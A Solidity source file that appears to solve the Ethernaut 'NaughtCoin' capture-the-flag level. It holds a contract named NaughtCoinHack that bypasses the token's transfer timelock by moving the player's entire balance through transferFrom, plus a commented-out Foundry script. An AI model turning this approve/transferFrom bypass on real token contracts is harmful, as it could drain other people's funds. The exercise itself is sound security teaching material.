// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {NaughtCoin} from "z_levels/NaughtCoin.sol";
// import {Script} from "forge-std/Script.sol";
// import {console} from "forge-std/console.sol";

// contract NaughtCoinScript is Script{

//     NaughtCoin public naughtCoin = NaughtCoin(0x73379d8B82Fda494ee59555f333DF7D44483fD58);

//     function run() external{
//         vm.startBroadcast(vm.envUint("PRIVATE_KEY"));
//         address user = vm.addr(0x3456);
//         vm.prank(user);
//         naughtCoin.transfer(user, type(uint256).max);
//         vm.stopBroadcast();
//     }
// }

interface INaughtCoin {
    function approve(address spender, uint256 amount) external returns (bool);
    function transferFrom(address from, address to, uint256 amount) external returns (bool);
    function balanceOf(address account) external view returns (uint256);
}

contract NaughtCoinHack {

    INaughtCoin public nc;

    constructor(address _target) {
        nc = INaughtCoin(_target);
    }

    function attack(address player) external {

        uint256 balance = nc.balanceOf(player);

        nc.transferFrom(player, address(1), balance);
    }

    function getBalance(address player) external view returns (uint256){
        return nc.balanceOf(player);
    }
}
